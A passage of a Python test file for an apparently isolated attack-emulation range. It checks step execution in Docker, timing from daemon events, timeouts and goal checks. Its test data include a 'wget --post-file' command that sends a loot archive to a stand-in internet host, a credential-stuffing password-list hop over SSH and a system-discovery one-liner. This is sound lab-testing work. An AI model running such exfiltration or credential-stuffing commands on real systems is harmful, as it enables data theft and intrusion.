            inner = tuple(command[command.index(ATTACKER_CONTAINER) + 1 :])
            number = len(launched)
            start = 1_795_472_122_000_000_000 + number * 1_000_000_000
            watch.feed(
                [
                    exec_event(
                        f"exec_create: {' '.join(inner)}",
                        f"e{number}",
                        start - 100,
                        ATTACKER_CONTAINER,
                        "bluefire-lab-r1-attacker",
                    ),
                    exec_event(
                        f"exec_start: {' '.join(inner)}",
                        f"e{number}",
                        start,
                        ATTACKER_CONTAINER,
                        "bluefire-lab-r1-attacker",
                    ),
                    exec_event(
                        "exec_die",
                        f"e{number}",
                        start + 500_000_000,
                        ATTACKER_CONTAINER,
                        "bluefire-lab-r1-attacker",
                        exitCode="0",
                    ),
                ]
            )

        def poll(self) -> int:
            return 0

    monkeypatch.setattr(range_path.subprocess, "Popen", Exec)
    monkeypatch.setattr(range_path, "GRACE_SECONDS", 0)

    record = range_path.Executor(run, range_path.Plan((step,), None, None), {}).step(step)

    expected = [
        list(transport.invocation(ATTACKER_CONTAINER, step.transport, tag, step.workdir, argv).docker_argv)
        for tag, argv in (
            ("engine:prereq:s02", step.prereqs[0]),
            ("step:s02", step.attack),
            ("cleanup:s02", step.undo),
        )
    ]
    assert launched == expected
    assert all(ATTACKER_CONTAINER in command and CONTAINER not in command for command in launched)
    assert (tmp_path / "raw" / "steps" / "s02" / "command").read_text() == (shlex.join(expected[1]) + "\n")
    assert (record["host"], record["account"]) == ("web", "webadmin")
    assert record["launcher"] == {"host": "attacker", "account": "root"}
    assert record["transport"] == {
        "kind": "ssh",
        "hops": [{"source": "attacker", "target": "web", "account": "webadmin"}],
        "credential": {
            "kind": "password-list",
            "path": "/tmp/credstuffuserpass.txt",
            "from_step": "s01",
        },
    }
    assert record["time_source"] == "daemon"
    assert record["cleanup_run"]["time_source"] == "daemon"


def test_a_transported_timeout_kills_the_tag_on_source_then_remote(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    step = transported_step(tmp_path, DOWNLOAD)
    assert step.transport is not None
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.containers.update({ATTACKER_CONTAINER, CONTAINER})
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.containers = {"attacker": ATTACKER_CONTAINER, "web": CONTAINER}
    executed = []
    launched: list[list[str]] = []

    def execute(identifier, script, timeout, tag, account):
        executed.append((identifier, script, timeout, tag, account))
        return SimpleNamespace(stdout="killed 1\n", stderr="", returncode=0)

    run.execute = execute

    class Hanging:
        returncode = None

        def __init__(self, command: list[str], *_, **__) -> None:
            launched.append(command)
            self.inner = tuple(command[command.index(ATTACKER_CONTAINER) + 1 :])
            watch.feed(
                [
                    exec_event(
                        f"exec_create: {' '.join(self.inner)}",
                        "timeout",
                        1_795_472_122_151_157_000,
                        ATTACKER_CONTAINER,
                        "bluefire-lab-r1-attacker",
                    ),
                    exec_event(
                        f"exec_start: {' '.join(self.inner)}",
                        "timeout",
                        1_795_472_122_151_157_163,
                        ATTACKER_CONTAINER,
                        "bluefire-lab-r1-attacker",
                    ),
                ]
            )

        def poll(self):
            return self.returncode

        def wait(self, timeout=None):
            self.returncode = 137
            watch.feed(
                [
                    exec_event(
                        "exec_die",
                        "timeout",
                        1_795_472_123_651_157_163,
                        ATTACKER_CONTAINER,
                        "bluefire-lab-r1-attacker",
                        exitCode="137",
                    )
                ]
            )
            return self.returncode

        def kill(self) -> None:
            self.returncode = 137

    monkeypatch.setattr(range_path.subprocess, "Popen", Hanging)
    executor = range_path.Executor(run, range_path.Plan((step,), None, None), {})

    found = executor.exec(step, "step:s02", step.attack, 0, tmp_path, "attack")

    assert found["timed_out"] and found["time_source"] == "daemon"
    assert launched and ATTACKER_CONTAINER in launched[0] and CONTAINER not in launched[0]
    assert [(call[0], call[4]) for call in executed] == [
        (ATTACKER_CONTAINER, "root"),
        (CONTAINER, "webadmin"),
    ]
    assert all(call[2] == range_path.KILL_SECONDS for call in executed)
    assert all(call[3] == "engine:kill" for call in executed)
    assert all("BLUEFIRE_TAG=step:s02" in call[1] for call in executed)
    assert [(entry["host"], entry["account"]) for entry in run.manifest["path"]["kills"]] == [
        ("attacker", "root"),
        ("web", "webadmin"),
    ]
    assert run.manifest["path"]["steps"] == []


def test_the_steps_times_are_the_daemons_exec_start_and_exec_die_of_its_command(tmp_path: Path) -> None:
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.containers.add(CONTAINER)
    start, end = 1_795_472_122_151_157_163, 1_795_472_123_651_157_163
    watch.feed(
        [
            exec_event("exec_create: sh -c true", "e1", start - 900),
            exec_event("exec_start: sh -c true", "e1", start - 800),
            exec_event("exec_die", "e1", start - 700, exitCode="0"),
            exec_event(f"exec_create: {COMMAND}", "e2", start - 100),
            exec_event(f"exec_start: {COMMAND}", "e2", start),
            exec_event("exec_die", "e2", end, exitCode="2"),
        ]
    )

    record = watch.exec_of(CONTAINER, COMMAND, set())
    times = range_path.daemon_times(record)

    assert times == {
        "started_ns": start,
        "ended_ns": end,
        "seconds": 1.5,
        "daemon_exit_code": 2,
        "exec_id": "e2",
        "time_source": "daemon",
    }
    # A claimed exec is not matched again, and another command on the container is not this one.
    assert watch.exec_of(CONTAINER, COMMAND, {"e2"}) is None
    assert watch.exec_of(CONTAINER, "sh -c false", set()) is None


def test_a_step_whose_exec_has_not_ended_has_no_daemon_times() -> None:
    assert range_path.daemon_times({"exec_id": "a", "start": 5}) == {}
    assert range_path.daemon_times(None) == {}


# s03's test of range one, and the times a loaded Docker daemon gave its exec: exec_die 0.749 s before
# exec_start. The container and exec IDs and the container's name are stand-ins.
UNAME = (
    'uname -a >> "/tmp/T1082.txt"; if [ -f /etc/lsb-release ]; then cat /etc/lsb-release >> "/tmp/T1082.txt"; '
    'fi; if [ -f /etc/redhat-release ]; then cat /etc/redhat-release >> "/tmp/T1082.txt"; fi; if [ -f '
    '/etc/issue ]; then cat /etc/issue >> "/tmp/T1082.txt"; fi; if [ -f /etc/os-release ]; then cat '
    '/etc/os-release >> "/tmp/T1082.txt"; fi; uptime >> "/tmp/T1082.txt"; cat "/tmp/T1082.txt" 2>/dev/null'
)
MISORDERED = [
    exec_event(f"exec_create: sh -c {UNAME}", "e3", 1_795_554_323_269_207_781),
    exec_event(f"exec_start: sh -c {UNAME}", "e3", 1_795_554_323_271_196_036),
    exec_event("exec_die", "e3", 1_795_554_322_521_993_782, exitCode="0"),
]


def test_a_step_whose_daemon_end_comes_before_its_start_is_timed_by_the_engines_clock(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    step = range_path.Step(
        id="s03",
        technique="T1082",
        guid=GUID,
        name="List OS Information",
        host="web",
        to=(),
        account="webadmin",
        workdir="/tmp",
        args={},
        timeout=60,
        cleanup="none",
        check=None,
        expect=(),
        attack=("sh", "-c", UNAME),
        prereqs=(),
        undo=None,
    )
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.containers.add(CONTAINER)
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.containers = {"web": CONTAINER}

    class Exec:
        """The docker client of the exec: the daemon reports its events while it runs, and it exits 0."""

        returncode = 0

        def __init__(self, *_, **__) -> None:
            watch.feed(MISORDERED)

        def poll(self) -> int:
            return 0

    monkeypatch.setattr(range_path.subprocess, "Popen", Exec)

    found = range_path.Executor(run, range_path.Plan((step,), None, None), {}).exec(
        step, "step:s03", step.attack, 60, tmp_path, "attack"
    )

    assert found["time_source"] == "engine clock (the daemon's exec_die came before its exec_start)"
    assert found["ended_ns"] >= found["started_ns"] and found["seconds"] >= 0
    assert watch.findings == []


def test_a_watch_that_does_not_report_a_steps_exec_in_time_stops_the_path(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    step = range_path.Step(
        id="s03",
        technique="T1082",
        guid=GUID,
        name="List OS Information",
        host="web",
        to=(),
        account="webadmin",
        workdir="/tmp",
        args={},
        timeout=60,
        cleanup="none",
        check=None,
        expect=(),
        attack=("sh", "-c", UNAME),
        prereqs=(),
        undo=None,
    )
    # A stalled `docker events`: the watch still runs, and reports nothing.
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.containers.add(CONTAINER)
    watch.alive = True
    monkeypatch.setattr(range_path, "EVENT_SECONDS", 0.1)
    monkeypatch.setattr(range_path, "WATCH_SECONDS", 0.1)
    run = a_sealed_run(tmp_path, watch)
    run.containers = {"web": CONTAINER}

    class Exec:
        returncode = 0

        def __init__(self, *_, **__) -> None:
            pass

        def poll(self) -> int:
            return 0

    monkeypatch.setattr(range_path.subprocess, "Popen", Exec)
    executor = range_path.Executor(run, range_path.Plan((step,), None, None), {})

    found = executor.exec(step, "step:s03", step.attack, 60, tmp_path, "attack")

    assert found["stopped"]
    assert "the event watch did not report the start of the exec of attack on web" in executor.stop_reason()


def test_an_earlier_engine_command_still_running_does_not_stop_a_step_the_watch_reported(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    step = range_path.Step(
        id="s03",
        technique="T1082",
        guid=GUID,
        name="List OS Information",
        host="web",
        to=(),
        account="webadmin",
        workdir="/tmp",
        args={},
        timeout=60,
        cleanup="none",
        check=None,
        expect=(),
        attack=("sh", "-c", UNAME),
        prereqs=(),
        undo=None,
    )
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.containers.add(CONTAINER)
    watch.alive = True
    # An effect check that outlived its timeout: its exec_die is still awaited when the next step runs.
    watch.expect("container", "exec_die", required=True, id=CONTAINER)
    monkeypatch.setattr(range_path, "EVENT_SECONDS", 0.1)
    monkeypatch.setattr(range_path, "WATCH_SECONDS", 0.1)
    run = a_sealed_run(tmp_path, watch)
    run.containers = {"web": CONTAINER}

    class Exec:
        returncode = 0

        def __init__(self, *_, **__) -> None:
            watch.feed(
                [
                    exec_event(f"exec_create: sh -c {UNAME}", "e4", 1_795_554_323_269_207_781),
                    exec_event(f"exec_start: sh -c {UNAME}", "e4", 1_795_554_323_271_196_036),
                    exec_event("exec_die", "e4", 1_795_554_323_521_993_782, exitCode="0"),
                ]
            )

        def poll(self) -> int:
            return 0

    monkeypatch.setattr(range_path.subprocess, "Popen", Exec)
    executor = range_path.Executor(run, range_path.Plan((step,), None, None), {})

    found = executor.exec(step, "step:s03", step.attack, 60, tmp_path, "attack")

    assert executor.stop_reason() is None and not found["stopped"]
    assert found["time_source"] == "daemon"


def tar_gz(members: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
        for name, content in members.items():
            info = tarfile.TarInfo(name)
            info.size = len(content)
            archive.addfile(info, io.BytesIO(content))
    return buffer.getvalue()


SECRET = b"SIGNING_KEY=stand-in\n"


def uploads(tmp_path: Path, body: bytes, peer: str = "10.1.0.4") -> Path:
    folder = tmp_path / "uploads"
    folder.mkdir()
    (folder / "1.bin").write_bytes(body)
    (folder / "index.tsv").write_text(f"1 {peer} {hashlib.sha256(body).hexdigest()} {len(body)}\n")
    return folder


def loot(inner: bytes = SECRET) -> bytes:
    stolen = tar_gz({"buildbot/": b"", "buildbot/signing.env": inner, "hostname": b"build\n"})
    return tar_gz({"tmp/stage/etc.tar.gz": stolen})


def goal(folder: Path, peer: str = "10.1.0.4") -> dict:
    return range_path.goal_check(folder, peer, "tmp/stage/etc.tar.gz", "buildbot/signing.env", SECRET)


def test_the_goal_passes_when_the_first_upload_holds_the_hosts_file_byte_for_byte(tmp_path: Path) -> None:
    found = goal(uploads(tmp_path, loot()))

    assert found["passed"], found
    assert found["observed"]["inner_sha256"] == hashlib.sha256(SECRET).hexdigest()


@pytest.mark.parametrize(
    ("body", "peer", "why"),
    [
        (loot(b"SIGNING_KEY=other\n"), "10.1.0.4", "differs from the file on the host"),
        (loot(), "10.1.0.9", "the first upload came from 10.1.0.4, not 10.1.0.9"),
        (tar_gz({"tmp/stage/other.tar.gz": b""}), "10.1.0.4", "the upload holds no tmp/stage/etc.tar.gz"),
        (
            tar_gz({"tmp/stage/etc.tar.gz": tar_gz({"hostname": b"x"})}),
            "10.1.0.4",
            "holds no buildbot/signing.env",
        ),
        (b"not an archive", "10.1.0.4", "an archive could not be read"),
    ],
)
def test_the_goal_fails_and_says_why(tmp_path: Path, body: bytes, peer: str, why: str) -> None:
    found = goal(uploads(tmp_path, body), peer)

    assert not found["passed"]
    assert why in found["why"]


def test_the_goal_fails_without_an_upload_or_with_a_stored_file_that_does_not_match_its_index(
    tmp_path: Path,
) -> None:
    empty = tmp_path / "empty"
    empty.mkdir()
    assert goal(empty)["why"] == "the stand-in internet stored no upload"

    folder = uploads(tmp_path, loot())
    (folder / "1.bin").write_bytes(b"changed")
    assert "does not have the SHA-256 in index.tsv" in goal(folder)["why"]


def indexed_uploads(folder: Path, entries: list[tuple[str, bytes]]) -> Path:
    folder.mkdir(parents=True)
    rows = []
    for number, (peer, body) in enumerate(entries, start=1):
        (folder / f"{number}.bin").write_bytes(body)
        rows.append(f"{number} {peer} {hashlib.sha256(body).hexdigest()} {len(body)}\n")
    (folder / "index.tsv").write_text("".join(rows))
    return folder


def matching_goal(folder: Path, body: bytes, peer: str = "10.1.0.4") -> dict:
    return range_path.matching_goal_check(
        folder,
        peer,
        hashlib.sha256(body).hexdigest(),
        "tmp/stage/etc.tar.gz",
        "buildbot/signing.env",
        SECRET,
    )


def test_the_matching_goal_ignores_an_earlier_legitimate_backup(tmp_path: Path) -> None:
    backup = tar_gz({"var/www/app/index.php": b"ordinary backup\n"})
    body = loot()
    folder = indexed_uploads(
        tmp_path / "matching-uploads",
        [("10.1.0.4", backup), ("10.1.0.4", body)],
    )

    found = matching_goal(folder, body)

    assert found["passed"], found
    assert found["observed"]["upload"] == "2"
    assert found["observed"]["inner_sha256"] == hashlib.sha256(SECRET).hexdigest()


def test_the_matching_goal_fails_when_no_row_matches_or_the_stored_file_disagrees(
    tmp_path: Path,
) -> None:
    body = loot()
    folder = indexed_uploads(tmp_path / "no-match", [("10.1.0.4", body)])
    missing = range_path.matching_goal_check(
        folder,
        "10.1.0.4",
        hashlib.sha256(b"another archive").hexdigest(),
        "tmp/stage/etc.tar.gz",
        "buildbot/signing.env",
        SECRET,
    )
    assert not missing["passed"]
    assert "no upload from 10.1.0.4 has SHA-256" in missing["why"]

    (folder / "1.bin").write_bytes(b"changed")
    changed = matching_goal(folder, body)
    assert not changed["passed"]
    assert "does not have the SHA-256 recorded in index.tsv" in changed["why"]


def test_the_matching_goal_verifies_the_indexed_size(tmp_path: Path) -> None:
    body = loot()
    folder = indexed_uploads(tmp_path / "wrong-size", [("10.1.0.4", body)])
    (folder / "index.tsv").write_text(f"1 10.1.0.4 {hashlib.sha256(body).hexdigest()} {len(body) + 1}\n")

    found = matching_goal(folder, body)

    assert not found["passed"]
    assert "bytes, not" in found["why"] and "recorded in index.tsv" in found["why"]


def test_the_matching_step_check_uses_the_same_verified_upload(tmp_path: Path) -> None:
    backup = tar_gz({"var/www/app/index.php": b"ordinary backup\n"})
    body = loot()
    folder = indexed_uploads(
        tmp_path / "raw" / "hosts" / "inet" / build.INET_UPLOADS.lstrip("/"),
        [("10.1.0.4", backup), ("10.1.0.4", body)],
    )
    assert folder.is_dir()
    run = SimpleNamespace(
        manifest={"path": {}},
        out=tmp_path,
        copy_out=lambda host, path: {"copied": host == "inet" and path == build.INET_UPLOADS},
    )
    executor = range_path.Executor(
        run,
        range_path.Plan((), None, "inet"),
        {"web": {"edge": "10.1.0.4"}},
    )
    digest = hashlib.sha256(body).hexdigest()
    executor.root = lambda host, script, tag, raw=False: (
        "pass",
        [{"kind": "run", "host": host, "stdout": f"{digest}  /tmp/loot.tar.gz\n"}],
    )
    check = range_path.Check(
        "upload",
        source="{ip:web@edge}",
        of=("web", "/tmp/loot.tar.gz"),
        selection="matching",
    )

    result, seen = executor.evaluate(check, SimpleNamespace(id="s10"), "")

    assert result == "pass"
    assert seen[-1]["matching upload"]["upload"] == "2"


def a_record(**changes) -> dict:
    record = {
        "id": "s10",
        "host": "web",
        "to": ["inet"],
        "account": "webadmin",
        "workdir": "/tmp",
        "technique": "T1048.002",
        "guid": GUID,
        "name": "Example test",
        "args": {"input_file": "/tmp/loot.tar.gz"},
        "argv": ["sh", "-c", "wget --post-file=/tmp/loot.tar.gz https://inet/upload"],
        "started_ns": 1_795_472_122_151_157_163,
        "ended_ns": 1_795_472_123_651_157_163,
        "started": "2026-11-23T22:15:22.151157Z",
        "ended": "2026-11-23T22:15:23.651157Z",
        "seconds": 1.5,
        "time_source": "daemon",
        "exit_code": 0,
        "happened": range_path.TOOK_EFFECT,
        "why": "the effect check passed",
        "check": {"result": "pass", "parts": []},
    }
    record.update(changes)
    return record


@pytest.mark.parametrize(
    ("phases", "allowed"),
    [
        ([("static", True), ("no way out", True), ("segmentation", True)], True),
        ([("static", True), ("no way out", True)], False),
        ([("static", False), ("no way out", True), ("segmentation", True)], False),
        ([("static", True), ("no way out", True), ("segmentation", False)], False),
    ],
)
def test_the_path_starts_only_once_every_phase_of_the_seal_before_it_has_passed(
    phases, allowed: bool
) -> None:
    recorded = [{"phase": name, "passed": passed, "checks": []} for name, passed in phases]

    assert range_path.sealed(recorded) is allowed


def a_sealed_run(tmp_path: Path, watch: engine.Watch) -> SimpleNamespace:
    """What the executor uses of the engine's run, for a range whose seal passed before the path."""

    phases = [{"phase": name, "passed": True, "checks": []} for name in range_path.BEFORE_PATH]
    record = {"planned": ["s01"], "steps": [], "goal": None, "stopped": None}
    return SimpleNamespace(
        phases=phases, watch=watch, manifest={"path": record}, out=tmp_path, containers={}, write=lambda: None
    )


def test_no_step_starts_once_the_event_watch_has_stopped(tmp_path: Path) -> None:
    plan = load(tmp_path, DOWNLOAD, a_step())
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    # The watch ran, and `docker events` has exited since: there is no finding, and nothing watches.
    watch.alive = False
    run = a_sealed_run(tmp_path, watch)

    range_path.Executor(run, plan, {}).run_path()

    assert run.manifest["path"]["steps"] == []
    assert "the event watch on the range stopped" in run.manifest["path"]["stopped"]


def test_a_spec_with_a_path_and_no_built_host_is_refused_with_the_fix(tmp_path: Path) -> None:
    seal_check = RANGE_ONE.parent / "seal-check.yaml"
    spec_file = tmp_path / "seal-check.yaml"
    spec_file.write_text(
        seal_check.read_text(encoding="utf-8")
        + "path:\n  steps:\n    - {id: s01, technique: T1082, host: left}\n",
        encoding="utf-8",
    )
    spec = range_spec.load(spec_file)

    with pytest.raises(range_spec.SpecError, match="build the path's hosts from base or leave the path out"):
        range_path.plan(spec, None)
    assert range_path.plan(range_spec.load(seal_check), None).steps == ()


def test_a_step_on_a_host_that_runs_a_pinned_image_is_refused_with_the_fix(tmp_path: Path) -> None:
    spec = range_spec.load(RANGE_ONE)
    # One host of a spec whose other hosts are built: web runs a pinned image instead.
    spec.hosts["web"] = dataclasses.replace(spec.hosts["web"], image="nginx@sha256:" + "0" * 64)

    with pytest.raises(range_spec.SpecError) as refused:
        range_path.load(spec, {"steps": [a_step()]}, technique(tmp_path, DOWNLOAD))

    assert "step s01 runs on web, which runs a pinned image" in str(refused.value)
    assert "so build web from base or run the step on another host" in str(refused.value)


def test_the_daemons_nanoseconds_are_written_to_the_microsecond_in_utc() -> None:
    assert range_path.iso(1_795_472_122_151_157_163) == "2026-11-23T22:15:22.151157Z"


def test_the_summary_shows_each_step_the_goal_and_the_first_steps_time() -> None:
    manifest = {
        "range": "range-one",
        "path": {
            "steps": [
                a_record(id="s01", seconds=98.2, happened=range_path.TOOK_EFFECT),
                a_record(
                    id="s02",
                    seconds=0.4,
                    time_source="engine clock (the daemon's exec events were not matched)",
                    happened=range_path.NO_EFFECT,
                    check={"result": "fail"},
                ),
            ],
            "goal": {"plain": "a file reaches inet", "passed": True, "why": "byte for byte"},
        },
    }

    text = range_path.summary(manifest)

    assert "| s01 | web | T1048.002 | Example test | 98.2 | 0 | took effect | pass |" in text
    assert "| 0.4 (engine clock) |" in text
    assert "Goal, a file reaches inet: passed." in text
    # The two steps run the same published test, as range one's two port scans do.
    assert "2 steps, which ran 1 published test." in text
    assert "The first step, s01, took 98.2 s." in text


def test_a_fill_puts_in_the_hosts_address_and_a_missing_one_is_an_error() -> None:
    addresses = {"web": {"edge": "10.1.0.4"}}

    assert range_path.fill("^{ip:web@edge} GET", addresses) == "^10.1.0.4 GET"
    with pytest.raises(KeyError):
        range_path.fill("{ip:web@inside}", copy.deepcopy(addresses))
